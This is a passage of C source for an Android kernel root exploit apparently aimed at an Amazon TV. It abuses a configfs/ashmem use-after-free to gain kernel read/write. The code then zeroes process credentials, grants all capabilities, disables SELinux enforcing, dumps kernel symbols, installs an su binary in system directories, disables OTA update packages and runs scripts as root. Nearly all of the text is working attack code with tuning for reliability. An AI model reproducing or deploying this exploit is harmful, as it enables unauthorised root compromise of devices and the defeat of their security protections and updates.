     * checkreqprot. It cannot reach initialized (+2) or the avc_callbacks
     * neighbour (-1..-4). If some future boot really did carry a leading
     * `disabled` bool (field order shifted by one), then +0/+1 would be
     * disabled+enforcing instead: still safe, and the functional block-device
     * probe below tells us whether enforcing actually changed. */
    uint8_t st[4] = {0};
    kernel_read_once(fd, g_profile.selinux_enforcing, st, sizeof(st));
    netlog("[perm] selinux_state=%08x raw=%02x %02x %02x %02x", g_profile.selinux_enforcing, st[0],
           st[1], st[2], st[3]);
    /* Accept only layouts where the write below is provably safe: st[1] is the
     * enforcing byte (== 1 while getenforce says 1), and initialized is st[2]
     * (measured) or st[3] (only if a leading `disabled` bool exists). */
    if (st[1] != 1 || (st[2] != 1 && st[3] != 1)) {
        netlog("[perm] unexpected selinux_state layout; NOT touching it");
        fsync(2);
        return 0;
    }
    before = st[1];
    uint32_t nb0 = 0, nb1 = 0;
    kernel_read_once(fd, g_profile.selinux_enforcing - 4, &nb0, sizeof(nb0));
    uint8_t zero1 = 0;
    kernel_write_once(fd, g_profile.selinux_enforcing + 1, &zero1, 1);
    kernel_read_once(fd, g_profile.selinux_enforcing, st, sizeof(st));
    kernel_read_once(fd, g_profile.selinux_enforcing - 4, &nb1, sizeof(nb1));
    after = st[1];
    int sysfs_enforce = -1, ef = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
    if (ef >= 0) {
        char c = '?';
        if (read(ef, &c, 1) == 1)
            sysfs_enforce = (c == '0') ? 0 : 1;
        close(ef);
    }
    /* Functional proof: as uid 0 but still in the shell domain, this open()
     * only succeeds once SELinux actually stops enforcing. */
    int bfd = open("/dev/block/mmcblk0p13", O_RDONLY | O_CLOEXEC);
    int bfd_errno = bfd < 0 ? errno : 0;
    if (bfd >= 0)
        close(bfd);
    netlog("[perm] enforcing %u->%u initialized=%u raw=%02x %02x %02x %02x sysfs_enforce=%d "
           "block_open=%s(%d) neighbour -4: %08x->%08x %s",
           before, after, st[2], st[0], st[1], st[2], st[3], sysfs_enforce,
           bfd >= 0 ? "ok" : "DENIED", bfd_errno, nb0, nb1, nb0 == nb1 ? "intact" : "CHANGED");
    fsync(2);
    return bfd >= 0;
}

static int kernel_read_u32(int fd, uint32_t target, uint32_t *value) {
    return kernel_read_once(fd, target, value, sizeof(*value)) == sizeof(*value);
}

static int kernel_ptr(uint32_t p) {
    return p >= 0xc0000000u && p < 0xf0000000u && !(p & 3u);
}

static int validate_runtime_profile(int fd) {
    char comm[17] = {0};
    uint32_t next = 0, previous = 0;
    if (kernel_read_once(fd, INIT_TASK + TASK_COMM_OFF, comm, 16) != 16 ||
        strncmp(comm, "swapper", 7)) {
        dprintf(2, "[-] profile anchor failed: init task comm=%s\n", comm);
        return 0;
    }
    if (!kernel_read_u32(fd, INIT_TASK_TASKS, &next) ||
        !kernel_read_u32(fd, INIT_TASK_TASKS + 4, &previous) || !kernel_ptr(next) ||
        !kernel_ptr(previous)) {
        dprintf(2, "[-] profile anchor failed: task list next=%08x previous=%08x\n", next,
                previous);
        return 0;
    }
    dprintf(2, "[profile] runtime anchors verified: comm=%s next=%08x previous=%08x\n", comm, next,
            previous);
    return 1;
}

static uint32_t find_current_task(int fd) {
    const uint32_t lowmem_min = g_profile.kernel_image_base + g_profile.kernel_size;
    char self_comm[17] = {0};
    prctl(PR_GET_NAME, self_comm, 0, 0, 0);
    uint32_t link = 0;
    if (!kernel_read_u32(fd, INIT_TASK_TASKS + 4, &link))
        return 0;
    dprintf(2, "[krw] walking task list head=%08x tail=%08x want=%s\n", INIT_TASK_TASKS, link,
            self_comm);
    fsync(2);

    for (unsigned count = 0; count < 4096; count++) {
        if (link == INIT_TASK_TASKS)
            break;
        if (link < lowmem_min || link >= 0xf0000000u || (link & 3u))
            return 0;
        uint32_t task = link - TASK_TASKS_OFF;
        if (task < lowmem_min || task >= 0xf0000000u)
            return 0;
        /* One 512-byte snapshot covers tasks.next/prev (0x300), cred and
         * real_cred (0x4b4/0x4b8) and comm (0x4bc): one read per task instead
         * of two, which matters inside the post-trigger window. */
        uint8_t snap[0x200];
        if (kernel_read_once(fd, task + TASK_TASKS_OFF, snap, sizeof(snap)) !=
            (ssize_t)sizeof(snap))
            return 0;
        const char *comm = (const char *)(snap + (TASK_COMM_OFF - TASK_TASKS_OFF));
        uint32_t prev = *(const uint32_t *)(snap + 4);
        if (!strncmp(comm, self_comm, 16)) {
            dprintf(2, "[krw] current task=%08x comm=%.16s steps=%u\n", task, comm, count);
            fsync(2);
            return task;
        }
        if (g_fast && (count & 127u) == 127u)
            dlog("krw walk count=%u link=%08x", count, link);
        if (prev == link)
            return 0;
        link = prev;
    }
    return 0;
}

static int patch_current_credentials(int fd, uint32_t task) {
    uint32_t real_cred = 0, cred = 0;
    if (!kernel_read_u32(fd, task + TASK_REAL_CRED_OFF, &real_cred) ||
        !kernel_read_u32(fd, task + TASK_CRED_OFF, &cred) || !kernel_ptr(real_cred) ||
        !kernel_ptr(cred))
        return 0;
    dprintf(2, "[root] real_cred=%08x cred=%08x\n", real_cred, cred);
    fsync(2);

    if (!kernel_zero_credential_ids(fd, cred) || !kernel_clear_securebits(fd, cred))
        return 0;
    uint32_t ids[9];
    if (kernel_read_once(fd, cred + 0x04, ids, sizeof(ids)) != sizeof(ids))
        return 0;
    for (unsigned i = 0; i < 9; i++)
        if (ids[i] != 0)
            return 0;
    dprintf(2, "[root] credential UID/GID fields and securebits zeroed\n");

    if (kernel_grant_full_caps(fd, cred)) {
        uint32_t eff[2] = {0, 0};
        kernel_read_once(fd, cred + g_profile.cred_cap_effective_off, eff, sizeof(eff));
        dprintf(2, "[root] capabilities granted cap_effective=%08x%08x\n", eff[1], eff[0]);
    } else {
        dprintf(2, "[-] capability grant failed (mount/setns su install may not work)\n");
    }
    fsync(2);
    return 1;
}

static void make_reclaimed_write_payload(uint32_t target) {
    memset(payload, 0, sizeof(payload));
    uint32_t a = g_write_value ? g_write_value : g_fake_fops, b = target;
    if (g_write_reverse) {
        a = target - 4u;
        b = g_write_value ? g_write_value : g_fake_fops;
    }
    put_a32(0x00, a);
    put_a32(0x04, b);
    put_a32(0x08, 0);
    put_a32(0x0c, 0);
    put_a32(0x10, 0);
    put_a32(0x14, 0);
    put_a32(0x18, PI_TASK);
    put_a32(0x1c, g_fake_lock);
    put_a32(0x20, 0);
}

static int validate_loaded_profile(char *error, size_t error_size) {
    if (strcmp(g_profile.exploit_path, "configfs-mm-reclaim-v1")) {
        snprintf(error, error_size, "unsupported exploit path: %s", g_profile.exploit_path);
        return 0;
    }
    const uint32_t addresses[] = {
        INIT_TASK,          PI_TASK,
        ASHMEM_FOPS,        ASHMEM_MISC_FOPS,
        g_profile.ashmem_open, g_profile.ashmem_release,
        g_profile.ashmem_ioctl, g_profile.ashmem_mmap,
        CONFIGFS_READ_FILE, CONFIGFS_WRITE_FILE,
        g_profile.selinux_status_page, g_profile.mem_map,
        g_profile.pfn_offset,
    };
    for (unsigned i = 0; i < sizeof(addresses) / sizeof(addresses[0]); i++)
        if (!kernel_ptr(addresses[i])) {
            snprintf(error, error_size, "profile contains invalid kernel address %08x",
                     addresses[i]);
            return 0;
        }
    const uint32_t offsets[] = {
        TASK_TASKS_OFF,           TASK_REAL_CRED_OFF,
        TASK_CRED_OFF,            TASK_COMM_OFF,
        g_profile.task_prio_off,  g_profile.task_static_prio_off,
        g_profile.task_normal_prio_off, g_profile.task_rt_priority_off,
        g_profile.task_sched_class_off, g_profile.task_pi_lock_off,
        g_profile.task_pi_waiters_off,  g_profile.task_pi_top_task_off,
        g_profile.task_pi_blocked_on_off,
    };
    for (unsigned i = 0; i < sizeof(offsets) / sizeof(offsets[0]); i++)
        if (offsets[i] >= 0x2000u || (offsets[i] & 3u)) {
            snprintf(error, error_size, "profile contains invalid structure offset %08x",
                     offsets[i]);
            return 0;
        }
    long processor_count = sysconf(_SC_NPROCESSORS_CONF);
    if (processor_count <= 0 || WAITER_CORE >= (uint32_t)processor_count ||
        CONSUMER_CORE >= (uint32_t)processor_count || WAITER_CORE >= CPU_SETSIZE ||
        CONSUMER_CORE >= CPU_SETSIZE || WAITER_CORE == CONSUMER_CORE ||
        CONSUMER_DELAY_US < 1000u || CONSUMER_DELAY_US > 1000000u) {
        snprintf(error, error_size, "profile contains invalid CPU or timing parameters");
        return 0;
    }
    if (TASK_REAL_CRED_OFF + 4 != TASK_CRED_OFF || TASK_CRED_OFF + 4 != TASK_COMM_OFF ||
        !kernel_ptr(g_profile.kernel_image_base) || !g_profile.kernel_size ||
        g_profile.kernel_similarity_ppm > 1000000u) {
        snprintf(error, error_size, "profile contains inconsistent layout metadata");
        return 0;
    }
    if (g_profile.futex_hash_len < 2 || g_profile.futex_hash_len > 3 ||
        (g_profile.futex_hash_buckets & (g_profile.futex_hash_buckets - 1)) ||
        !g_profile.futex_hash_buckets || g_profile.futex_hash_buckets > KS_HASH_MAX) {
        snprintf(error, error_size, "profile contains invalid futex hash parameters");
        return 0;
    }
    if (!(g_profile.task_pi_lock_off < g_profile.task_pi_waiters_off &&
          g_profile.task_pi_waiters_off < g_profile.task_pi_top_task_off &&
          g_profile.task_pi_top_task_off < g_profile.task_pi_blocked_on_off) ||
        g_profile.task_pi_blocked_on_off + 4 >= RECLAIM_DATA - 0x400) {
        snprintf(error, error_size, "profile contains inconsistent task PI offsets");
        return 0;
    }
    if (g_profile.page_struct_size < 16u || g_profile.page_struct_size > 128u ||
        (g_profile.page_struct_size & 3u) || (g_profile.lowmem_va_sub & 0xffffffu)) {
        snprintf(error, error_size, "profile contains invalid lowmem layout parameters");
        return 0;
    }
    if (g_profile.stamp_socket_kind > 2 || g_profile.stamp_copy_depth < 0x40 ||
        g_profile.stamp_waiter_depth < 0x40 || g_profile.stamp_copy_depth > 0x2000 ||
        g_profile.stamp_waiter_depth > 0x2000) {
        snprintf(error, error_size, "profile contains invalid stamp geometry");
        return 0;
    }
    return 1;
}

static void apply_tuning(void) {
    g_hash_len = g_profile.futex_hash_len;
    g_hash_seed = g_profile.futex_hash_seed;
    g_hash_mask = g_profile.futex_hash_buckets - 1;
}

#ifndef CLONE_NEWNS
#define CLONE_NEWNS 0x00020000
#endif
#ifndef TIOCSCTTY
#define TIOCSCTTY 0x540E
#endif

#define SU_LOCAL "/data/local/tmp/gl/su"

static int write_self_copy(const char *dst) {
    int in = open("/proc/self/exe", O_RDONLY | O_CLOEXEC);
    if (in < 0)
        return 0;
    int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
    if (out < 0) {
        close(in);
        return 0;
    }
    char buf[65536];
    ssize_t n;
    int ok = 1;
    while ((n = read(in, buf, sizeof(buf))) > 0)
        if (write(out, buf, (size_t)n) != n) {
            ok = 0;
            break;
        }
    if (n < 0)
        ok = 0;
    fchmod(out, 0755);
    close(in);
    close(out);
    return ok;
}

static pid_t find_pid_by_comm(const char *name) {
    DIR *d = opendir("/proc");
    if (!d)
        return -1;
    struct dirent *e;
    pid_t found = -1;
    while ((e = readdir(d))) {
        if (e->d_name[0] < '0' || e->d_name[0] > '9')
            continue;
        char path[64], comm[64] = {0};
        snprintf(path, sizeof(path), "/proc/%s/comm", e->d_name);
        int fd = open(path, O_RDONLY | O_CLOEXEC);
        if (fd < 0)
            continue;
        ssize_t n = read(fd, comm, sizeof(comm) - 1);
        close(fd);
        if (n > 0) {
            comm[n] = 0;
            char *nl = strchr(comm, '\n');
            if (nl)
                *nl = 0;
            if (!strcmp(comm, name)) {
                found = (pid_t)atoi(e->d_name);
                break;
            }
        }
    }
    closedir(d);
    return found;
}

static int same_mount_ns(pid_t other) {
    char a[64], b[64];
    ssize_t na = readlink("/proc/self/ns/mnt", a, sizeof(a) - 1);
    snprintf(b, sizeof(b), "/proc/%d/ns/mnt", other);
    char t[64];
    ssize_t nb = readlink(b, t, sizeof(t) - 1);
    if (na <= 0 || nb <= 0)
        return 0;
    a[na] = 0;
    t[nb] = 0;
    return !strcmp(a, t);
}

static int mount_su_in_dir(const char *dir) {
    if (mount("tmpfs", dir, "tmpfs", 0, "mode=0755,size=2m") != 0)
        return 0;
    char dst[256];
    snprintf(dst, sizeof(dst), "%s/su", dir);
    return write_self_copy(dst) && access(dst, X_OK) == 0;
}

/* Post-root kernel-log capture that survives the watchdog reset.
 *
 * The TV has no pstore/last_kmsg and /dev/kmsg is 0600 root, so the only way
 * to see an oops is to copy the ring buffer to /data from inside the exploit
 * while it is still root. Each record is fsync'd, so a hard reset still leaves
 * the panic text on disk. Runs in a forked child so it cannot disturb main. */
/* Rolling full-ring-buffer capture.
 *
 * Why not read()/dev/kmsg: that starts at the *current* position, so it misses
 * everything already logged, and it returns EPIPE (errno 32) whenever a record
 * is overwritten - which used to abort the loop after 3 records.  Instead we
 * call syslog(READ_ALL) every second and rewrite the whole buffer, fsync'd, so
 * the last snapshot (<=1 s old) survives even a hard hang / WDT reset.  Skipped
 * when the tail is unchanged, to keep post-hit disk I/O near zero. */
static void kmsg_capture_child(void) {
    prctl(PR_SET_NAME, "glkmsg", 0, 0, 0);
    const char *path = "/data/local/tmp/kmsgring.log";
    int bufsz = (int)syscall(__NR_syslog, 10 /*SIZE_BUFFER*/, NULL, 0);
    if (bufsz < 65536)
        bufsz = 1 << 20;
    if (bufsz > (4 << 20))
        bufsz = 4 << 20;
    char *buf = mmap(NULL, (size_t)bufsz, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (buf == MAP_FAILED) {
        netlog("kmsgring mmap FAIL");
        _exit(0);
    }
    netlog("kmsgring capture %s bufsz=%d", path, bufsz);
    static char last_tail[256];
    unsigned iter = 0, slow = 0;
    int crit_last = 0;
    for (;;) {
        int n = (int)syscall(__NR_syslog, 3 /*READ_ALL*/, buf, bufsz);
        if (n > 0) {
            /* I/O budget: /data is ~88% full, so rewriting the whole (1-4 MB)
             * ring every second is itself a hazard. Write immediately only
             * while an oops/panic signature is present (with panic_on_oops=0
             * the box keeps running after an oops, so this actually catches
             * it), otherwise at most one heartbeat write per 10 s. */
            int crit = (memmem(buf, (size_t)n, "cut here", 8) != NULL) ||
                       (memmem(buf, (size_t)n, "BUG:", 4) != NULL) ||
                       (memmem(buf, (size_t)n, "Oops", 4) != NULL) ||
                       (memmem(buf, (size_t)n, "Unable to handle", 16) != NULL) ||
                       (memmem(buf, (size_t)n, "kernel BUG at", 13) != NULL) ||
                       (memmem(buf, (size_t)n, "Internal error", 14) != NULL) ||
                       (memmem(buf, (size_t)n, "Kernel panic", 12) != NULL) ||
                       (memmem(buf, (size_t)n, "watchdog", 8) != NULL);
            int tn = n < (int)sizeof(last_tail) ? n : (int)sizeof(last_tail);
            char *tail = buf + n - tn;
            int changed = (memcmp(tail, last_tail, (size_t)tn) != 0) ||
                          (tn != (int)strlen(last_tail));
            if (crit || changed) {
                memcpy(last_tail, tail, (size_t)tn);
                /* While critical, write every pass; otherwise throttle. */
                if (crit || (++slow >= 20) || crit_last) {
                    slow = 0;
                    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
                    if (fd >= 0) {
                        (void)!write(fd, buf, (size_t)n);
                        fdatasync(fd);
                        close(fd);
                    }
                    netlog("kmsgring iter=%u n=%d crit=%d", iter, n, crit);
                }
            }
            crit_last = crit;
        }
        iter++;
        usleep(500000);
    }
    _exit(0);
}

/* Exact live symbol map.
 *
 * ab1432.elf is a *different* build of this kernel (jenkins@TWTPSA385 vs the
 * live TWTPSA388), so every symbol we use had to be hand-fixed with a
 * per-function delta (ashmem +0x94, configfs +4).  As root, /proc/kallsyms
 * reports the real addresses for THIS build, so one read removes all that
 * guesswork.  Forked and run first thing after root, fsync'd, because the
 * window before the box resets can be only a few seconds. */
static void kallsyms_dump_child(void) {
    prctl(PR_SET_NAME, "glksym", 0, 0, 0);
    /* kptr_restrict zeroes every address in /proc/kallsyms for unprivileged
     * readers (our patched cred does not always carry effective CAP_SYSLOG).
     * Lift it first so the dump is actually the live symbol map. */
    int kp = open("/proc/sys/kernel/kptr_restrict", O_WRONLY | O_CLOEXEC);
    if (kp >= 0) {
        (void)!write(kp, "0\n", 2);
        close(kp);
    }
    const char *path = "/data/local/tmp/kallsyms.txt";
    int in = open("/proc/kallsyms", O_RDONLY | O_CLOEXEC);
    if (in < 0) {
        netlog("kallsyms open FAIL errno=%d", errno);
        _exit(0);
    }
    int out = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (out < 0) {
        netlog("kallsyms create FAIL errno=%d", errno);
        _exit(0);
    }
    static char kb[1 << 16];
    long total = 0;
    for (;;) {
        ssize_t n = read(in, kb, sizeof(kb));
        if (n <= 0)
            break;
        ssize_t off = 0;
        while (off < n) {
            ssize_t w = write(out, kb + off, (size_t)(n - off));
            if (w <= 0)
                goto done;
            off += w;
        }
        total += n;
    }
done:
    fdatasync(out);
    close(out);
    close(in);
    netlog("kallsyms dumped %ld bytes -> %s", total, path);
    _exit(0);
}

/* Post-root memory snapshot: logs the pressure figures that distinguish a
 * "low-memory vmscan" death from a trigger-tail death (MemFree ~30 MB with
 * swap nearly full vs MemFree >300 MB). */
static void log_meminfo(void) {
    int fd = open("/proc/meminfo", O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        netlog("meminfo FAIL errno=%d", errno);
        return;
    }
    static char mb[4096];
    ssize_t n = read(fd, mb, sizeof(mb) - 1);
    close(fd);
    if (n <= 0)
        return;
    mb[n] = 0;
    char *save = NULL;
    for (char *line = strtok_r(mb, "\n", &save); line; line = strtok_r(NULL, "\n", &save)) {
        if (!strncmp(line, "MemFree:", 8) || !strncmp(line, "MemAvailable:", 13) ||
            !strncmp(line, "SwapFree:", 9) || !strncmp(line, "SwapTotal:", 10))
            netlog("mem %s", line);
    }
    int vf = open("/proc/vmstat", O_RDONLY | O_CLOEXEC);
    if (vf >= 0) {
        n = read(vf, mb, sizeof(mb) - 1);
        close(vf);
        if (n > 0) {
            mb[n] = 0;
            save = NULL;
            for (char *line = strtok_r(mb, "\n", &save); line; line = strtok_r(NULL, "\n", &save)) {
                if (!strncmp(line, "oom_kill ", 9) || !strncmp(line, "pgmajfault ", 11) ||
                    !strncmp(line, "allocstall_normal ", 18) || !strncmp(line, "pgsteal_kswapd ", 15))
                    netlog("vm %s", line);
            }
        }
    }
}

/* GL_SNAP: dump a few kernel objects right after root so the leftover damage
 * can be compared against the offline image on the PC. */
static void snap_dump(int fd, uint32_t addr, size_t len, const char *name) {
    static uint8_t sbuf[0x800];
    if (len > sizeof(sbuf))
        len = sizeof(sbuf);
    ssize_t n = kernel_read_once(fd, addr, sbuf, len);
    netlog("snap %s addr=%08x ret=%zd", name, addr, n);
    if (n <= 0)
        return;
    char path[96];
    snprintf(path, sizeof(path), "/data/local/tmp/gl/snap_%s.bin", name);
    int f = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (f >= 0) {
        (void)!write(f, sbuf, (size_t)n);
        fsync(f);
        close(f);
    }
    size_t show = (size_t)n < 0x60 ? (size_t)n : 0x60;
    for (size_t i = 0; i + 4 <= show; i += 4) {
        uint32_t v;
        memcpy(&v, sbuf + i, 4);
        netlog("snap %s +%02x=%08x", name, (unsigned)i, v);
    }
}

static void install_su(int fd) {
    (void)fd;
    /* The binary is copied to SU_LOCAL before the trigger: a 3.8 MB
     * page-cache write after the hit can enter direct reclaim and stall. */
    if (access(SU_LOCAL, X_OK) == 0)
        return;
    write_self_copy(SU_LOCAL);
    dprintf(2, "[su] local su=%s installed\n", SU_LOCAL);
}

static int mount_su_all(void) {
    const char *dirs[] = {"/system/xbin", "/system/sbin", "/vendor/xbin"};
    pid_t adbd = find_pid_by_comm("adbd");
    if (adbd > 0 && !same_mount_ns(adbd)) {
        char ns[64];
        snprintf(ns, sizeof(ns), "/proc/%d/ns/mnt", adbd);
        int nsfd = open(ns, O_RDONLY | O_CLOEXEC);
        if (nsfd >= 0) {
            syscall(__NR_setns, nsfd, CLONE_NEWNS);
            close(nsfd);
        }
    }
    for (unsigned i = 0; i < sizeof(dirs) / sizeof(dirs[0]); i++) {
        struct stat st;
        if (stat(dirs[i], &st) == 0 && mount_su_in_dir(dirs[i])) {
            dprintf(2, "[su] mounted %s/su (bare su ready)\n", dirs[i]);
            return 1;
        }
    }
    dprintf(2, "[su] bare-su mount failed (needs Permissive); use %s\n", SU_LOCAL);
    return 0;
}

static void run_pm(const char *action, const char *pkg) {
    netlog("ota pm %s %s enter", action, pkg);
    pid_t c = fork();
    if (c == 0) {
        int nul = open("/dev/null", O_RDWR);
        if (nul >= 0) {
            dup2(nul, 1);
            dup2(nul, 2);
            if (nul > 2)
                close(nul);
        }
        setresgid(0, 0, 0);
        setresuid(0, 0, 0);
        execl("/system/bin/pm", "pm", action, pkg, (char *)NULL);
        _exit(127);
    }
    if (c > 0) {
        int st = 0;
        while (waitpid(c, &st, 0) < 0 && errno == EINTR) {
        }
        int ok = WIFEXITED(st) && WEXITSTATUS(st) == 0;
        netlog("ota pm %s %s ret=%d ok=%d", action, pkg, st, ok);
        dprintf(2, "[ota] pm %s %s %s\n", action, pkg, ok ? "ok" : "not applied");
    }
}

static void disable_ota(void) {
    static const char *const packages[][2] = {
        {"disable-user", "com.amazon.device.software.ota"},
        {"clear", "com.amazon.device.software.ota"},
        {"disable", "com.amazon.device.software.ota.override"},
        {"disable-user", "com.amazon.sneakpeek"},
        {"disable", "com.amazon.client.metrics"},
    };
    for (unsigned i = 0; i < sizeof(packages) / sizeof(packages[0]); i++)
        run_pm(packages[i][0], packages[i][1]);
    netlog("ota sleep 3");
    sleep(3);
    pid_t s = fork();
    if (s == 0) {
        execl("/system/bin/sync", "sync", (char *)NULL);
        _exit(127);
    }
    netlog("ota sync enter pid=%d", (int)s);
    if (s > 0)
        while (waitpid(s, NULL, 0) < 0 && errno == EINTR) {
        }
    netlog("ota sync done");
    dprintf(2, "[ota] done\n");
}

static const char *base_name(const char *path) {
    const char *slash = strrchr(path, '/');
    return slash ? slash + 1 : path;
}

static void run_root_script(const char *path) {
    dprintf(2, "[exec] running %s as uid=%d\n", path, getuid());
    fsync(2);
    pid_t p = fork();
    if (p == 0) {
        set_root_env();
        char dir[4096];
        snprintf(dir, sizeof(dir), "%s", path);
        char *slash = strrchr(dir, '/');
        if (slash && slash != dir) {
            *slash = 0;
            chdir(dir);
        } else {
            chdir("/data/local/tmp");
        }
        execl("/system/bin/sh", "sh", path, (char *)NULL);
        _exit(127);
    }
    if (p > 0) {
        int st = 0;
        while (waitpid(p, &st, 0) < 0 && errno == EINTR) {
        }
        int code = WIFEXITED(st) ? WEXITSTATUS(st) : -1;
        dprintf(2, "[exec] %s exited status=%d\n", path, code);
        fsync(2);
    }
}

static void lower_oom_score(void) {
    static const char *const paths[] = {"/proc/self/oom_score_adj", "/proc/self/oom_adj"};
    for (unsigned i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        int fd = open(paths[i], O_WRONLY | O_CLOEXEC);
        if (fd < 0)
            continue;
        ssize_t n = write(fd, "-1000", 5);
        close(fd);
        if (n == 5) {
            dprintf(2, "[i] oom score lowered via %s\n", paths[i]);
            return;
        }
    }
    dprintf(2, "[!] could not lower oom score; continuing unprotected\n");
}

static void retry_or_hold(void) {
    dlog("retry_or_hold tries=%d", g_tries);
    /* A live hit means ashmem_misc.fops points into our reclaim socket page.
     * execv/_exit would close the CLOEXEC reclaim sockets and free that page,
     * leaving a dangling fops pointer. GL_NO_RETRY_EXEC keeps the process (and
     * thus the page) alive instead. */
    if (getenv("GL_NO_RETRY_EXEC") && g_hit_ok) {
        dlog("retry suppressed (GL_NO_RETRY_EXEC); holding reclaim page alive");
        dprintf(2, "[-] holding (GL_NO_RETRY_EXEC) to keep reclaim page alive\n");
        if (!g_no_sync)
            fsync(2);
        for (;;)
            pause();
    }
    if (g_tries > 1) {
        char buf[16];
        snprintf(buf, sizeof(buf), "%d", g_tries - 1);
        setenv("GL_TRIES", buf, 1);
        dprintf(2, "[retry] clean failure; re-exec with %d tries left\n", g_tries - 1);
        fsync(2);
        execv("/proc/self/exe", g_argv);
    }
    dprintf(2, "[-] out of tries; exiting cleanly\n");
    fsync(2);
    _exit(7);
}

/* Android exposes a libcutils-labelled named ashmem node that the shell
 * domain may open even when /dev/ashmem itself is SELinux-blocked. */
static const char *find_ashmem_path(void) {
    static char path[128];
    DIR *d = opendir("/dev");
    if (d) {
        struct dirent *e;
        while ((e = readdir(d)) != NULL) {
            if (strncmp(e->d_name, "ashmem", 6))
                continue;
            if (!strcmp(e->d_name, "ashmem"))
                continue;
            snprintf(path, sizeof(path), "/dev/%s", e->d_name);
            if (access(path, R_OK | W_OK) == 0) {
                closedir(d);
                return path;
            }
        }
        closedir(d);
    }
    return "/dev/ashmem";
}

/* ashmem_open() allocates a fresh area with kmem_cache_alloc(GFP_KERNEL). On
 * this 1.4 GB box that allocation can enter direct reclaim and stall for
 * seconds, which loses the race against the ~2 s post-trigger reset. Holding a
 * few pre-opened areas lets us free one right before the hijacked open so the
 * allocation comes off the per-CPU slab freelist instead. */
static int g_warm_fds[64];
static int g_warm_n;

static int warm_ashmem_cache(void) {
    const char *path = find_ashmem_path();
    int want = 8;
    const char *wn = getenv("GL_WARM_N");
    if (wn && *wn)
        want = atoi(wn);
    if (want > (int)(sizeof(g_warm_fds) / sizeof(g_warm_fds[0])))
        want = (int)(sizeof(g_warm_fds) / sizeof(g_warm_fds[0]));
    if (want < 0)
        want = 0;
    for (int i = 0; i < want; i++) {
        int fd = open(path, O_RDWR | O_CLOEXEC | O_LARGEFILE);
        if (fd < 0)
            break;
        g_warm_fds[g_warm_n++] = fd;
    }
    dprintf(2, "[warm] pre-opened %d ashmem areas (%s) for slab warm-up\n", g_warm_n, path);
    return g_warm_n;
}

/* filp_cachep objects are freed through RCU, so closing files at the last
 * moment does not make them available to the post-hit open(). Close them well
 * before the trigger, wait out a grace period, and leave the freed objects on
 * this core's slab lists. The post-hit open then needs no new slab page. */
static int warm_file_cache(int n) {
    int fds[256];
    if (n <= 0)
        return 0;
    if (n > (int)(sizeof(fds) / sizeof(fds[0])))
        n = (int)(sizeof(fds) / sizeof(fds[0]));
    pin_core(0);
    int made = 0;
    for (int i = 0; i < n; i++) {
        int fd = open("/dev/null", O_RDONLY | O_CLOEXEC);
        if (fd < 0)
            break;
        fds[made++] = fd;
    }
    for (int i = 0; i < made; i++)
        close(fds[i]);
    dprintf(2, "[warm] file cache: opened+closed %d files; waiting for RCU\n", made);
    usleep(500000);
    return made;
}

static void usage(const char *program) {
    dprintf(2,
            "Usage: %s [--profiles DIR | --profile FILE] [--check-profile] [--leak-test] [--tries N] [--exec SCRIPT]\n"
            "       %s --client COMMAND...\n"
            "       %s --listener-test\n",
            program, program, program);
}

static unsigned long long mono_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (unsigned long long)ts.tv_sec * 1000ULL + (unsigned long long)ts.tv_nsec / 1000000ULL;
}

/* Holder mode: the rb_erase write can land in the dying process's stale
 * pi_state cleanup, i.e. after the in-process scan window and after the
 * reclaim sockets would be freed. A child forked before the trigger inherits
 * every reclaim socket (keeping the payload page allocated), waits for the
 * parent's exit, then scans for the marker and, if the hijack is live, opens
 * ashmem and runs the KRW/root chain in its own right. */
static int holder_log(const char *fmt, ...) {
    static int lf = -2;
    if (lf == -2) {
        const char *p = getenv("GL_HOLDER_LOG");
        if (!p)
            p = "/data/local/tmp/gl/holder.txt";
        lf = open(p, O_WRONLY | O_CREAT | O_APPEND, 0644);
    }
    if (lf < 0)
        return -1;
    char b[320];
    int n = 0;
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    n += snprintf(b + n, sizeof(b) - n, "[%ld.%03ld] ", (long)ts.tv_sec,
                  (long)(ts.tv_nsec / 1000000L));
    va_list ap;
    va_start(ap, fmt);
    n += vsnprintf(b + n, sizeof(b) - n, fmt, ap);
    va_end(ap);
    if (n > (int)sizeof(b) - 2)
        n = (int)sizeof(b) - 2;
    b[n++] = '\n';
    ssize_t w = write(lf, b, (size_t)n);
    (void)w;
    fsync(lf);
    return 0;
}

static void holder_child(int rfd) {
    char c;
    while (read(rfd, &c, 1) > 0) {
    }
    close(rfd);
    /* The parent is gone; its exit path runs the stale-pi_state cleanup.
     * Give that a moment, then look for the marker. */
    usleep(300000);
    holder_log("parent gone pid=%d; scan fake_fops=%08x target=%08x", (int)getpid(),
               g_fake_fops, g_write_target);
    int hit = -1;
    unsigned long long t0 = mono_ms();
    while (mono_ms() - t0 < 15000) {
        hit = find_fake_fops_word(GL_FOPS_ERASE_MARKER_OFF, g_write_target);
        if (hit < 0)
            hit = find_fake_fops_word(GL_FOPS_ERASE_MARKER_OFF, g_write_target | 1u);
        if (hit >= 0)
            break;
        usleep(2000);
    }
    unsigned elapsed = (unsigned)(mono_ms() - t0);
    if (hit < 0) {
        holder_log("no marker after %u ms; ashmem untouched", elapsed);
        _exit(0);
    }
    holder_log("marker slot=%d after %u ms; hijack live, page held", hit, elapsed);
    g_hit_ok = 1;
    const char *path = g_ashmem_path ? g_ashmem_path : find_ashmem_path();
    int afd = open(path, O_RDWR | O_CLOEXEC | O_LARGEFILE);
    errno = 0;
    long gsz = ioctl(afd, ASHMEM_GET_SIZE);
    holder_log("open fd=%d gsz=%ld ge=%d path=%s", afd, gsz, errno, path ? path : "?");
    if (afd < 0)
        for (;;)
            pause();
    uint32_t check = 0;
    if (!kernel_read_u32(afd, g_fake_fops + g_profile.fops_read_off, &check) ||
        check != CONFIGFS_READ_FILE) {
        holder_log("probe failed value=%08x errno=%d; holding page", check, errno);
        for (;;)
            pause();
    }
